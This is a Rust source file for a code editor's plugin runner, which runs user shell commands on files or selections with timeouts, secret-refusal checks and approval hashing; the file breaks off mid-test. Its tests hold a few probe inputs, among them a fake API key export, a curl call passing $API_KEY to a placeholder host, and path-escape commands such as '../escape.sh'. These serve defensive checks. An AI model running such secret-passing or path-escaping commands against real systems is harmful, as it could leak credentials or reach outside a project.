//! The Plugin Runner (#40): user-defined shell commands that run on the
//! current file or the selected text.
//!
//! A plugin has a name, a shell command (or a small script), what it works
//! on, and optionally a shortcut, file patterns and "run on save". Personal
//! plugins live in settings.toml; a project's live in `.acky/plugins.toml`
//! (shared, so written with `project_dir::write_shared`, and never holding
//! secrets). Commands run with `sh -c` in the project folder, in a thread,
//! with a timeout; a plugin from a project's file only runs once its
//! owner has approved it (see `Workspace::plugin_approved`).
//!
//! **On the file** ([`Mode::File`]): the file is saved first, the command
//! gets its path in `$FILE` and edits it, and the editor takes the result
//! as one undoable edit. **On the selection** ([`Mode::Selection`]): the
//! command gets the text on stdin and in `$SELECTION`, and its output
//! replaces it, again as one undo step.
//!
//! Environment: `FILE`, `PROJECT`, `LINE` (the caret's, 1-based) and
//! `SELECTION` (only for selections up to 64 KB: the system limits what an
//! environment can hold; stdin always has the whole selection).

use std::io::{Read, Write};
use std::ops::Range;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::{self, Receiver};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

/// `.acky/plugins.toml`.
pub const PROJECT_FILE: &str = "plugins.toml";

/// What a plugin works on.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Mode {
    /// The file: `$FILE`, edited by the command and reloaded.
    #[default]
    File,
    /// The selected text: stdin and `$SELECTION` in, stdout replaces it.
    Selection,
}

impl Mode {
    pub fn label(self) -> &'static str {
        match self {
            Mode::File => "File",
            Mode::Selection => "Selection",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Plugin {
    pub name: String,
    pub mode: Mode,
    /// A shell command, or a script of several lines.
    pub command: String,
    /// Recorded shortcut text such as "Cmd+Alt+F"; empty for none.
    pub shortcut: String,
    /// File-name patterns it applies to ("*.go, *.html"; `*` matches any
    /// run of characters). Empty: any file.
    pub files: String,
    /// Run after each save of a matching file (file plugins).
    pub on_save: bool,
    /// Selection plugins: run without a selection and give the command no
    /// text; its output goes in at the caret, replacing any selection.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub insert: bool,
    /// The icon's name (`panels::plugin_icons`). Empty or unknown: the
    /// generic one.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub icon: String,
    /// Show it in the right tool strip (#59).
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub pinned: bool,
    /// Off: listed, but it doesn't run, on save or otherwise (#12). Only
    /// `enabled = false` is written.
    #[serde(skip_serializing_if = "is_on")]
    pub enabled: bool,
    /// Its tile and tool strip colour by name (green, cyan, purple,
    /// orange, red, pink); empty picks one from the name (#12).
    #[serde(skip_serializing_if = "String::is_empty")]
    pub colour: String,
    /// Seconds before its command is ended, so a stuck one can't hang.
    /// None: `plugin_timeout_secs` from Settings (30).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub timeout: Option<u32>,
}

fn is_on(on: &bool) -> bool {
    *on
}

impl Default for Plugin {
    fn default() -> Self {
        Self {
            name: String::new(),
            mode: Mode::default(),
            command: String::new(),
            shortcut: String::new(),
            files: String::new(),
            on_save: false,
            insert: false,
            icon: String::new(),
            pinned: false,
            enabled: true,
            colour: String::new(),
            timeout: None,
        }
    }
}

/// The shape of `.acky/plugins.toml`.
#[derive(Default, Serialize, Deserialize)]
struct ProjectFile {
    #[serde(default)]
    plugins: Vec<Plugin>,
}

/// Where a plugin comes from.
#[derive(Clone, Debug, PartialEq, Eq, Hash)]
pub struct Id {
    pub project: bool,
    pub name: String,
}

/// The longest a plugin may run, in seconds.
pub const MAX_TIMEOUT: u32 = 600;

impl Plugin {
    /// How long it may run, given the default from Settings.
    pub fn timeout_secs(&self, default: u32) -> u32 {
        self.timeout.unwrap_or(default).clamp(1, MAX_TIMEOUT)
    }

    /// Whether this plugin applies to `path`'s file name.
    pub fn applies_to(&self, path: &Path) -> bool {
        let name = path
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let patterns: Vec<&str> = self
            .files
            .split([',', ' ', '\n'])
            .map(str::trim)
            .filter(|p| !p.is_empty())
            .collect();
        patterns.is_empty() || patterns.iter().any(|p| glob(p, &name))
    }
}

/// `*` matches any run of characters (including none), case-sensitively.
pub(crate) fn glob(pattern: &str, text: &str) -> bool {
    let parts: Vec<&str> = pattern.split('*').collect();
    if parts.len() == 1 {
        return pattern == text;
    }
    let mut rest = text;
    for (i, part) in parts.iter().enumerate() {
        if i == 0 {
            let Some(after) = rest.strip_prefix(part) else {
                return false;
            };
            rest = after;
        } else if i == parts.len() - 1 {
            return rest.ends_with(part) && rest.len() >= part.len();
        } else {
            let Some(at) = rest.find(part) else {
                return false;
            };
            rest = &rest[at + part.len()..];
        }
    }
    true
}

/// Starting points offered in Settings.
pub fn examples() -> Vec<Plugin> {
    let file = |name: &str, command: &str, files: &str| Plugin {
        name: name.into(),
        mode: Mode::File,
        command: command.into(),
        files: files.into(),
        ..Plugin::default()
    };
    vec![
        file("gofmt", "gofmt -w \"$FILE\"", "*.go"),
        file("goimports", "goimports -w \"$FILE\"", "*.go"),
        file(
            "prettier",
            "prettier --write \"$FILE\"",
            "*.html, *.css, *.js, *.json, *.md, *.yaml, *.yml",
        ),
        Plugin {
            name: "Wrap in PREFIX and POSTFIX".into(),
            mode: Mode::Selection,
            command: "echo \"PREFIX\"\ncat\necho \"POSTFIX\"".into(),
            ..Plugin::default()
        },
    ]
}

// ---- the project's file --------------------------------------------------

/// Plugins from a file you chose (#12): a project's plugins.toml, or a
/// settings.toml with a `[[plugins]]` list.
pub fn import(path: &Path) -> Result<Vec<Plugin>, String> {
    let name = path
        .file_name()
        .map_or_else(String::new, |n| n.to_string_lossy().into_owned());
    let text = std::fs::read_to_string(path).map_err(|e| format!("Couldn't open {name}: {e}"))?;
    let file: ProjectFile =
        toml::from_str(&text).map_err(|e| format!("Couldn't read {name}: {e}"))?;
    if file.plugins.is_empty() {
        return Err(format!("No plugins in {name}"));
    }
    Ok(file.plugins)
}

/// The project's plugins, and the file's text (what an approval is for).
/// A missing file is no plugins; a broken one says why.
pub fn load_project(root: &Path) -> (Vec<Plugin>, String, Option<String>) {
    let path = root.join(crate::project_dir::DIR).join(PROJECT_FILE);
    let Ok(text) = std::fs::read_to_string(&path) else {
        return (Vec::new(), String::new(), None);
    };
    match toml::from_str::<ProjectFile>(&text) {
        Ok(file) => (file.plugins, text, None),
        Err(e) => (
            Vec::new(),
            text,
            Some(format!("Couldn't read .acky/{PROJECT_FILE}: {e}")),
        ),
    }
}

/// Extensions of scripts a command may run by name (`fix.py`).
const SCRIPT_EXTENSIONS: &[&str] = &[
    "sh", "bash", "zsh", "fish", "py", "rb", "pl", "js", "mjs", "cjs", "ts", "php", "lua", "tcl",
];

/// The project files `plugins` run (#49), relative to the project and
/// sorted: scripts a command names (`./scripts/format.sh`,
/// `python tools/fix.py`, `$PROJECT/bin/lint`), and the file a task
/// runner reads (the Makefile for `make`, `package.json` for npm). An
/// approval covers these as well as `.acky/plugins.toml`: a pull can change
/// them without touching that file.
pub fn scripts(root: &Path, plugins: &[Plugin]) -> Vec<PathBuf> {
    let Ok(top) = root.canonicalize() else {
        return Vec::new();
    };
    let mut found = std::collections::BTreeSet::new();
    let mut add = |name: &str| {
        let name = ["$PROJECT/", "${PROJECT}/"]
            .iter()
            .find_map(|p| name.strip_prefix(p))
            .unwrap_or(name);
        let path = top.join(name);
        // Inside the project (no `..` out of it, no absolute path
        // elsewhere), and a file.
        if let Ok(real) = path.canonicalize()
            && real.starts_with(&top)
            && real.is_file()
            && let Ok(rel) = real.strip_prefix(&top)
        {
            found.insert(rel.to_path_buf());
        }
    };
    for plugin in plugins {
        let words = plugin
            .command
            .split(|c: char| c.is_whitespace() || ";|&()<>`'\"=,".contains(c))
            .filter(|w| !w.is_empty());
        for word in words {
            let runner: &[&str] = match word {
                "make" | "gmake" => &["Makefile", "makefile", "GNUmakefile"],
                "just" => &["justfile", "Justfile", ".justfile"],
                "npm" | "yarn" | "pnpm" | "bun" => &["package.json"],
                "task" => &["Taskfile.yml", "Taskfile.yaml"],
                _ => &[],
            };
            for name in runner {
                add(name);
            }
            let script = Path::new(word)
                .extension()
                .is_some_and(|e| SCRIPT_EXTENSIONS.contains(&e.to_string_lossy().as_ref()));
            if word.contains('/') || script {
                add(word);
            }
        }
    }
    found.into_iter().collect()
}

/// What each of `plugins`' project files holds, by its path (a SHA-256 of
/// it): what an approval records, so a change asks again.
pub fn script_hashes(
    root: &Path,
    plugins: &[Plugin],
) -> std::collections::BTreeMap<String, String> {
    use sha2::Digest;
    scripts(root, plugins)
        .into_iter()
        .map(|rel| {
            let hash = std::fs::read(root.join(&rel))
                .map(|bytes| crate::suggestions::catalog::hex(&sha2::Sha256::digest(bytes)))
                .unwrap_or_else(|_| "missing".to_owned());
            (rel.display().to_string(), hash)
        })
        .collect()
}

/// Write the project's plugins. Shared and committable, so keys never go
/// in: `write_shared` refuses secret-looking names, and a command that sets
/// a secret (`API_KEY=…`) is refused here. Returns the text written.
pub fn save_project(root: &Path, plugins: &[Plugin]) -> Result<String, String> {
    for p in plugins {
        if p.command.lines().any(crate::project_dir::sets_a_secret) {
            return Err(format!(
                "Not saved: the command of “{}” sets a key or password, and .acky/ may be \
                 committed. Read secrets from the environment instead.",
                p.name
            ));
        }
    }
    let dir = crate::project_dir::ensure(root).map_err(|e| e.to_string())?;
    let text = toml::to_string(&ProjectFile {
        plugins: plugins.to_vec(),
    })
    .map_err(|e| e.to_string())?;
    crate::project_dir::write_shared(&dir.join(PROJECT_FILE), &text)?;
    Ok(text)
}

// ---- the interpreter -----------------------------------------------------

/// What runs a script (#12): the program its `#!` line names, or `sh`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Interpreter {
    /// The program's name: `bash`, `python3`.
    pub program: String,
    /// How it's shown: "Bash", "Python 3".
    pub label: String,
    /// Where it is; None when it isn't installed.
    pub path: Option<PathBuf>,
    /// How to colour the script.
    pub lang: crate::highlight::Lang,
}

/// The interpreter of `script`, from its first line.
pub fn interpreter(script: &str) -> Interpreter {
    let first = script.lines().next().unwrap_or("").trim_end_matches('\r');
    let Some(line) = first.strip_prefix("#!") else {
        return named("sh", Some(PathBuf::from("/bin/sh")));
    };
    let mut words = line.split_whitespace();
    let Some(command) = words.next() else {
        return named("sh", Some(PathBuf::from("/bin/sh")));
    };
    let base = command.rsplit('/').next().unwrap_or(command);
    if base == "env" {
        // `env [-S] [-u NAME] program args…`: the first word that isn't
        // an option (or an option's value).
        let mut program = None;
        while let Some(word) = words.next() {
            match word {
                "-u" | "-P" => {
                    words.next();
                }
                w if w.starts_with('-') || w.contains('=') => {}
                w => {
                    program = Some(w);
                    break;
                }
            }
        }
        let program = program.unwrap_or("");
        let path = std::env::split_paths(&crate::lsp::child_path())
            .map(|d| d.join(program))
            .find(|p| !program.is_empty() && executable(p));
        return named(program, path);
    }
    let path = PathBuf::from(command);
    named(base, executable(&path).then_some(path))
}

fn executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

fn named(program: &str, path: Option<PathBuf>) -> Interpreter {
    use crate::highlight::Lang;
    let (label, lang) = match program {
        "sh" | "dash" => ("sh".to_owned(), Lang::Shell),
        "bash" => ("Bash".to_owned(), Lang::Shell),
        "zsh" => ("Zsh".to_owned(), Lang::Shell),
        "python3" => ("Python 3".to_owned(), Lang::Python),
        "python" => ("Python".to_owned(), Lang::Python),
        "node" => ("Node".to_owned(), Lang::JavaScript),
        "ruby" => ("Ruby".to_owned(), Lang::Plain),
        "perl" => ("Perl".to_owned(), Lang::Plain),
        other => (other.to_owned(), Lang::Plain),
    };
    Interpreter {
        program: program.to_owned(),
        label,
        path,
        lang,
    }
}

// ---- running -------------------------------------------------------------

/// The largest selection put in `$SELECTION`.
pub const SELECTION_ENV_MAX: usize = 64 * 1024;

/// The environment for a run: `FILE`, `PROJECT`, `LINE` and, for a
/// selection that's small enough, `SELECTION`.
pub fn environment(
    file: Option<&Path>,
    project: &Path,
    line: usize,
    selection: Option<&str>,
) -> Vec<(String, String)> {
    let mut env = vec![
        (
            "FILE".to_owned(),
            file.map(|f| f.display().to_string()).unwrap_or_default(),
        ),
        ("PROJECT".to_owned(), project.display().to_string()),
        ("LINE".to_owned(), line.to_string()),
    ];
    if let Some(text) = selection.filter(|t| t.len() <= SELECTION_ENV_MAX) {
        env.push(("SELECTION".to_owned(), text.to_owned()));
    }
    env
}

/// What to run.
pub struct Spec {
    pub command: String,
    pub cwd: PathBuf,
    pub env: Vec<(String, String)>,
    pub stdin: Option<String>,
    pub timeout: Duration,
}

/// What came back from a command that finished.
#[derive(Debug, PartialEq, Eq)]
pub struct Output {
    pub stdout: String,
    pub stderr: String,
}

/// A running command: its result arrives on `result`; `stop` ends it.
pub struct Running {
    pub result: Receiver<Result<Output, String>>,
    stop: Arc<AtomicBool>,
}

impl Running {
    pub fn stop(&self) {
        self.stop.store(true, Ordering::Relaxed);
    }
}

/// The most output kept from a command.
const MAX_OUTPUT: usize = 8 << 20;

/// Run `spec` with `sh -c` on a thread. `wake` is called when it's done.
pub fn run(spec: Spec, wake: impl Fn() + Send + 'static) -> Running {
    let (send, result) = mpsc::channel();
    let stop = Arc::new(AtomicBool::new(false));
    let flag = stop.clone();
    std::thread::spawn(move || {
        let _ = send.send(execute(&spec, &flag));
        wake();
    });
    Running { result, stop }
}

fn execute(spec: &Spec, stop: &AtomicBool) -> Result<Output, String> {
    use std::os::unix::process::CommandExt;
    use std::process::{Command, Stdio};
    // A `#!` script runs as a file, so the system starts its interpreter;
    // anything else is a shell command. Either way with a PATH that has
    // Homebrew's tools, which an app started from the Dock lacks.
    let script = if spec.command.starts_with("#!") {
        let found = interpreter(&spec.command);
        if found.path.is_none() {
            return Err(format!(
                "{} isn't installed (not on your PATH)",
                found.program
            ));
        }
        Some(script_file(&spec.command).map_err(|e| format!("Couldn't write the script: {e}"))?)
    } else {
        None
    };
    let mut command = match &script {
        Some(file) => Command::new(file),
        None => {
            let mut sh = Command::new("sh");
            sh.arg("-c").arg(&spec.command);
            sh
        }
    };
    command
        .env("PATH", crate::lsp::child_path())
        .current_dir(&spec.cwd)
        .envs(spec.env.iter().map(|(k, v)| (k, v)))
        .stdin(if spec.stdin.is_some() {
            Stdio::piped()
        } else {
            Stdio::null()
        })
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        // Its own process group, so a timeout or Stop ends the whole
        // script and what it started.
        .process_group(0);
    let mut child = command
        .spawn()
        .map_err(|e| format!("Couldn't start it: {e}"))?;
    let pid = child.id();
    // Feed stdin and read both outputs on their own threads, so a big
    // selection or a chatty command can't block each other.
    let feeder = child
        .stdin
        .take()
        .zip(spec.stdin.clone())
        .map(|(mut pipe, text)| {
            std::thread::spawn(move || {
                let _ = pipe.write_all(text.as_bytes());
            })
        });
    let reader = |mut pipe: Box<dyn Read + Send>| {
        std::thread::spawn(move || {
            let mut bytes = Vec::new();
            let _ = (&mut pipe)
                .take(MAX_OUTPUT as u64 + 1)
                .read_to_end(&mut bytes);
            bytes
        })
    };
    let out = child.stdout.take().map(|p| reader(Box::new(p)));
    let err = child.stderr.take().map(|p| reader(Box::new(p)));

    let started = Instant::now();
    let status = loop {
        if let Some(status) = child.try_wait().map_err(|e| e.to_string())? {
            break Ok(status);
        }
        let why = if stop.load(Ordering::Relaxed) {
            Some("Stopped".to_owned())
        } else if started.elapsed() >= spec.timeout {
            let t = spec.timeout;
            Some(if t.as_secs() >= 1 {
                format!("Timed out after {} s", t.as_secs())
            } else {
                format!("Timed out after {} ms", t.as_millis())
            })
        } else {
            None
        };
        if let Some(why) = why {
            // The whole group: `sh` and anything it started.
            if let Some(group) = rustix::process::Pid::from_raw(pid as i32) {
                let _ = rustix::process::kill_process_group(group, rustix::process::Signal::KILL);
            }
            let _ = child.kill();
            let _ = child.wait();
            break Err(why);
        }
        std::thread::sleep(Duration::from_millis(15));
    };
    if let Some(f) = feeder {
        let _ = f.join();
    }
    let bytes = |h: Option<std::thread::JoinHandle<Vec<u8>>>| {
        h.and_then(|h| h.join().ok()).unwrap_or_default()
    };
    let (stdout, stderr) = (bytes(out), bytes(err));
    let status = status?;
    let stderr = String::from_utf8_lossy(&stderr).into_owned();
    if !status.success() {
        let code = status
            .code()
            .map_or("was ended by a signal".to_owned(), |c| {
                format!("exited with {c}")
            });
        let detail = tail(stderr.trim_end(), 20);
        return Err(if detail.is_empty() {
            format!("The command {code}")
        } else {
            format!("The command {code}:\n{detail}")
        });
    }
    if stdout.len() > MAX_OUTPUT {
        return Err("The command's output is over 8 MB".into());
    }
    let stdout = String::from_utf8(stdout)
        .map_err(|_| "The command's output isn't text (not UTF-8)".to_owned())?;
    Ok(Output { stdout, stderr })
}

/// The script in a file only you can read and run, removed when dropped.
/// Windows line endings become Unix ones: with a `\r` on the `#!` line the
/// system looks for `/bin/bash\r`.
fn script_file(text: &str) -> std::io::Result<tempfile::TempPath> {
    use std::os::unix::fs::PermissionsExt;
    let mut file = tempfile::Builder::new()
        .prefix("acky-plugin-")
        .permissions(std::fs::Permissions::from_mode(0o700))
        .tempfile()?;
    file.write_all(text.replace("\r\n", "\n").as_bytes())?;
    file.flush()?;
    // Closed before it runs: a file open for writing can't be executed.
    Ok(file.into_temp_path())
}

/// The last `lines` lines of `text`.
fn tail(text: &str, lines: usize) -> String {
    let all: Vec<&str> = text.lines().collect();
    all[all.len().saturating_sub(lines)..].join("\n")
}

// ---- applying results ------------------------------------------------------

/// What replaces a selection: the command's output, without one trailing
/// newline when the selection didn't end with one (`echo` adds it).
pub fn selection_result(selection: &str, output: &str) -> String {
    if !selection.ends_with('\n')
        && let Some(trimmed) = output.strip_suffix('\n')
    {
        return trimmed.strip_suffix('\r').unwrap_or(trimmed).to_owned();
    }
    output.to_owned()
}

/// The smallest single edit that turns `old` into `new`: the char range of
/// `old` to replace and its replacement. None when they're the same. Keeps
/// carets, folds and bookmarks outside the change where they are.
pub fn minimal_edit(old: &str, new: &str) -> Option<(Range<usize>, String)> {
    if old == new {
        return None;
    }
    let (a, b): (Vec<char>, Vec<char>) = (old.chars().collect(), new.chars().collect());
    let prefix = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let suffix = a[prefix..]
        .iter()
        .rev()
        .zip(b[prefix..].iter().rev())
        .take_while(|(x, y)| x == y)
        .count();
    Some((
        prefix..a.len() - suffix,
        b[prefix..b.len() - suffix].iter().collect(),
    ))
}

#[cfg(test)]
mod tests {

    #[test]
    fn plugins_are_imported_from_a_project_file_or_settings() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("plugins.toml");
        std::fs::write(
            &file,
            "theme = \"x\"\n[[plugins]]\nname = \"Tidy\"\ncommand = \"cat\"\n",
        )
        .unwrap();
        let got = import(&file).unwrap();
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].name, "Tidy");
        std::fs::write(&file, "nonsense = [").unwrap();
        assert!(
            import(&file)
                .unwrap_err()
                .starts_with("Couldn't read plugins.toml")
        );
        std::fs::write(&file, "theme = \"x\"\n").unwrap();
        assert_eq!(import(&file).unwrap_err(), "No plugins in plugins.toml");
    }
    use super::*;

    fn spec(command: &str, stdin: Option<&str>, timeout_ms: u64) -> Spec {
        Spec {
            command: command.into(),
            cwd: std::env::temp_dir(),
            env: environment(None, Path::new("/p"), 1, stdin),
            stdin: stdin.map(str::to_owned),
            timeout: Duration::from_millis(timeout_ms),
        }
    }

    fn run_now(spec: Spec) -> Result<Output, String> {
        execute(&spec, &AtomicBool::new(false))
    }

    #[test]
    fn globs_match_file_names() {
        let plugin = |files: &str| Plugin {
            files: files.into(),
            ..Plugin::default()
        };
        let go = Path::new("/p/cmd/main.go");
        assert!(plugin("").applies_to(go), "empty: any file");
        assert!(plugin("*.go").applies_to(go));
        assert!(plugin("*.html, *.go").applies_to(go));
        assert!(plugin("main.*").applies_to(go));
        assert!(plugin("m*n.g*").applies_to(go));
        assert!(plugin("main.go").applies_to(go));
        assert!(!plugin("*.html").applies_to(go));
        assert!(!plugin("main").applies_to(go));
        assert!(!plugin("*.go").applies_to(Path::new("/p/main.gohtml")));
        assert!(plugin("*").applies_to(go));
        assert!(plugin("Makefile").applies_to(Path::new("/p/Makefile")));
    }

    #[test]
    fn the_wrap_example_from_the_issue_wraps_the_selection() {
        // echo PREFIX; echo $SELECTION; echo POSTFIX, with the text on stdin
        // too.
        let out = run_now(spec(
            "echo \"PREFIX\"\necho \"$SELECTION\"\necho \"POSTFIX\"",
            Some("hello"),
            5_000,
        ))
        .unwrap();
        assert_eq!(out.stdout, "PREFIX\nhello\nPOSTFIX\n");
        // The editor drops the final newline when the selection had none.
        assert_eq!(
            selection_result("hello", &out.stdout),
            "PREFIX\nhello\nPOSTFIX"
        );
        assert_eq!(selection_result("hello\n", &out.stdout), out.stdout);
        // stdin works like a filter.
        let out = run_now(spec("tr a-z A-Z", Some("shout"), 5_000)).unwrap();
        assert_eq!(selection_result("shout", &out.stdout), "SHOUT");
    }

    #[test]
    fn the_environment_and_folder_are_set() {
        let dir = tempfile::tempdir().unwrap();
        let mut s = spec(
            "printf '%s|%s|%s|%s' \"$FILE\" \"$PROJECT\" \"$LINE\" \"$(pwd -P)\"",
            None,
            5_000,
        );
        s.cwd = dir.path().to_path_buf();
        s.env = vec![
            ("FILE".into(), "/p/a.go".into()),
            ("PROJECT".into(), "/p".into()),
            ("LINE".into(), "7".into()),
        ];
        let out = run_now(s).unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        assert_eq!(out.stdout, format!("/p/a.go|/p|7|{}", cwd.display()));
    }

    #[test]
    fn failures_say_why_and_keep_stderr() {
        let err = run_now(spec("echo 'bad input' >&2; exit 3", None, 5_000)).unwrap_err();
        assert_eq!(err, "The command exited with 3:\nbad input");
        let err = run_now(spec("exit 1", None, 5_000)).unwrap_err();
        assert_eq!(err, "The command exited with 1");
        let err = run_now(spec("printf '\\377'", None, 5_000)).unwrap_err();
        assert!(err.contains("isn't text"), "{err}");
        // Only the end of a long complaint.
        let err = run_now(spec("seq 1 100 >&2; exit 2", None, 5_000)).unwrap_err();
        assert!(err.contains("\n100") && !err.contains("\n50\n"), "{err}");
    }

    #[test]
    fn a_slow_command_is_ended_with_everything_it_started() {
        let marker = tempfile::tempdir().unwrap().keep().join("child-ran");
        let started = Instant::now();
        // A grandchild that would write a file after 2 s, if it survived.
        let command = format!("(sleep 2; touch {}) & sleep 30", marker.display());
        let err = run_now(spec(&command, None, 300)).unwrap_err();
        assert_eq!(err, "Timed out after 300 ms");
        assert!(started.elapsed() < Duration::from_secs(5));
        std::thread::sleep(Duration::from_millis(2_500));
        assert!(!marker.exists(), "the group was killed");
        // Stop does the same.
        let flag = Arc::new(AtomicBool::new(false));
        let running = {
            let flag = flag.clone();
            std::thread::spawn(move || execute(&spec("sleep 30", None, 60_000), &flag))
        };
        std::thread::sleep(Duration::from_millis(200));
        flag.store(true, Ordering::Relaxed);
        assert_eq!(running.join().unwrap().unwrap_err(), "Stopped");
    }

    #[test]
    fn a_big_selection_goes_through_stdin_without_deadlock() {
        let text = "line\n".repeat(400_000); // 2 MB each way
        let out = run_now(spec("cat", Some(&text), 20_000)).unwrap();
        assert_eq!(out.stdout.len(), text.len());
        // Too big for the environment: stdin only.
        assert!(
            !environment(None, Path::new("/p"), 1, Some(&text))
                .iter()
                .any(|(k, _)| k == "SELECTION")
        );
        let env = environment(Some(Path::new("/p/a.go")), Path::new("/p"), 7, Some("hi"));
        assert!(env.contains(&("SELECTION".into(), "hi".into())));
        assert!(env.contains(&("FILE".into(), "/p/a.go".into())));
        assert!(env.contains(&("LINE".into(), "7".into())));
    }

    #[test]
    fn run_reports_on_a_channel() {
        let running = run(spec("echo hi", None, 5_000), || {});
        let out = running
            .result
            .recv_timeout(Duration::from_secs(5))
            .unwrap()
            .unwrap();
        assert_eq!(out.stdout, "hi\n");
    }

    #[test]
    fn the_smallest_edit_keeps_everything_around_it() {
        assert_eq!(minimal_edit("same", "same"), None);
        assert_eq!(
            minimal_edit("a\nb  \nc\n", "a\nb\nc\n"),
            Some((3..5, String::new()))
        );
        assert_eq!(minimal_edit("abc", "abXc"), Some((2..2, "X".into())));
        assert_eq!(minimal_edit("", "new"), Some((0..0, "new".into())));
        assert_eq!(minimal_edit("old", ""), Some((0..3, String::new())));
        // Chars, not bytes.
        assert_eq!(minimal_edit("é-é", "é+é"), Some((1..2, "+".into())));
    }

    #[test]
    fn each_plugin_can_have_its_own_time_limit() {
        let mut p = Plugin::default();
        assert_eq!(p.timeout_secs(30), 30, "Settings' default");
        p.timeout = Some(90);
        assert_eq!(p.timeout_secs(30), 90, "its own");
        p.timeout = Some(0);
        assert_eq!(p.timeout_secs(30), 1, "never none at all");
        p.timeout = Some(5000);
        assert_eq!(p.timeout_secs(30), MAX_TIMEOUT);
        // Written only when set, and read back.
        let dir = tempfile::tempdir().unwrap();
        let mut plugins = vec![
            Plugin {
                name: "Slow".into(),
                command: "sleep 60".into(),
                timeout: Some(90),
                ..Plugin::default()
            },
            Plugin {
                name: "Quick".into(),
                command: "true".into(),
                ..Plugin::default()
            },
        ];
        let text = save_project(dir.path(), &plugins).unwrap();
        assert_eq!(text.matches("timeout").count(), 1, "{text}");
        assert!(text.contains("timeout = 90"), "{text}");
        let (loaded, _, _) = load_project(dir.path());
        assert_eq!(loaded, plugins);
        plugins[0].timeout = None;
        let text = save_project(dir.path(), &plugins).unwrap();
        assert!(!text.contains("timeout"), "{text}");
    }

    #[test]
    fn the_projects_file_round_trips_and_never_holds_secrets() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(load_project(dir.path()), (vec![], String::new(), None));
        let plugins = vec![
            Plugin {
                name: "gofmt".into(),
                command: "gofmt -w \"$FILE\"".into(),
                files: "*.go".into(),
                on_save: true,
                ..Plugin::default()
            },
            Plugin {
                name: "Wrap".into(),
                mode: Mode::Selection,
                command: "echo A\ncat\necho B".into(),
                shortcut: "Cmd+Alt+W".into(),
                ..Plugin::default()
            },
        ];
        let text = save_project(dir.path(), &plugins).unwrap();
        let (loaded, read, error) = load_project(dir.path());
        assert_eq!((loaded, read, error), (plugins.clone(), text, None));
        // Secrets are refused, and nothing is written.
        let mut leaky = plugins.clone();
        leaky[0].command = "export OPENAI_API_KEY=sk-123\ngofmt".into();
        let err = save_project(dir.path(), &leaky).unwrap_err();
        assert!(err.contains("sets a key or password"), "{err}");
        assert_eq!(load_project(dir.path()).0, plugins);
        // A command that only reads one is fine.
        leaky[0].command = "curl -H \"Authorization: $API_KEY\" x".into();
        assert!(save_project(dir.path(), &leaky).is_ok());
        // A broken file is reported, not fatal.
        std::fs::write(
            dir.path().join(".acky/plugins.toml"),
            "[[plugins]\nname = 1",
        )
        .unwrap();
        let (none, _, error) = load_project(dir.path());
        assert!(none.is_empty() && error.unwrap().contains("plugins.toml"));
    }

    #[test]
    fn plugins_are_on_unless_switched_off() {
        let old: ProjectFile =
            toml::from_str("[[plugins]]\nname = \"a\"\ncommand = \"cat\"\n").unwrap();
        assert!(old.plugins[0].enabled);
        assert!(Plugin::default().enabled);
        let on = toml::to_string(&ProjectFile {
            plugins: vec![Plugin {
                name: "a".into(),
                ..Plugin::default()
            }],
        })
        .unwrap();
        assert!(!on.contains("enabled"));
        let off = toml::to_string(&ProjectFile {
            plugins: vec![Plugin {
                enabled: false,
                ..Plugin::default()
            }],
        })
        .unwrap();
        assert!(off.contains("enabled = false"));
    }

    #[test]
    fn insert_is_written_only_when_on() {
        let file = |plugin: Plugin| {
            toml::to_string(&ProjectFile {
                plugins: vec![plugin],
            })
            .unwrap()
        };
        assert!(!file(Plugin::default()).contains("insert"));
        let on = file(Plugin {
            name: "make hash".into(),
            mode: Mode::Selection,
            insert: true,
            ..Plugin::default()
        });
        assert!(on.contains("insert = true"), "{on}");
        let back: ProjectFile = toml::from_str(&on).unwrap();
        assert!(back.plugins[0].insert);
    }

    #[test]
    fn finds_the_project_scripts_a_command_runs() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        for f in [
            "scripts/format.sh",
            "tools/fix.py",
            "bin/lint",
            "Makefile",
            "package.json",
            "notes.txt",
        ] {
            std::fs::create_dir_all(root.join(f).parent().unwrap()).unwrap();
            std::fs::write(root.join(f), "x").unwrap();
        }
        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("evil.sh"), "x").unwrap();
        let plugin = |command: &str| Plugin {
            command: command.into(),
            ..Plugin::default()
        };
        let names = |command: &str| -> Vec<String> {
            scripts(root, &[plugin(command)])
                .iter()
                .map(|p| p.display().to_string())
                .collect()
        };
        assert_eq!(
            names("./scripts/format.sh \"$FILE\""),
            ["scripts/format.sh"]
        );
        assert_eq!(names("python3 tools/fix.py --in=$FILE"), ["tools/fix.py"]);
        assert_eq!(
            names("$PROJECT/bin/lint && make lint-templates"),
            ["Makefile", "bin/lint"]
        );
        assert_eq!(names("npm run --silent fmt"), ["package.json"]);
        assert_eq!(
            names("#!/bin/bash\ncd \"$PROJECT\"\n./scripts/format.sh | tee x"),
            ["scripts/format.sh"]
        );
        // Not scripts, not in the project, or not there.
        assert!(names("gofmt -w notes.txt").is_empty());
        assert!(names("../escape.sh; /usr/bin/env sh").is_empty());
        let evil = outside.path().join("evil.sh").display().to_string();
        assert!(names(&format!("sh {evil}")).is_empty());
        assert!(names("./scripts/missing.sh").is_empty());
    }

    #[test]
    fn a_changed_script_changes_its_hash() {
        let dir = tempfile::tempdir().unwrap();
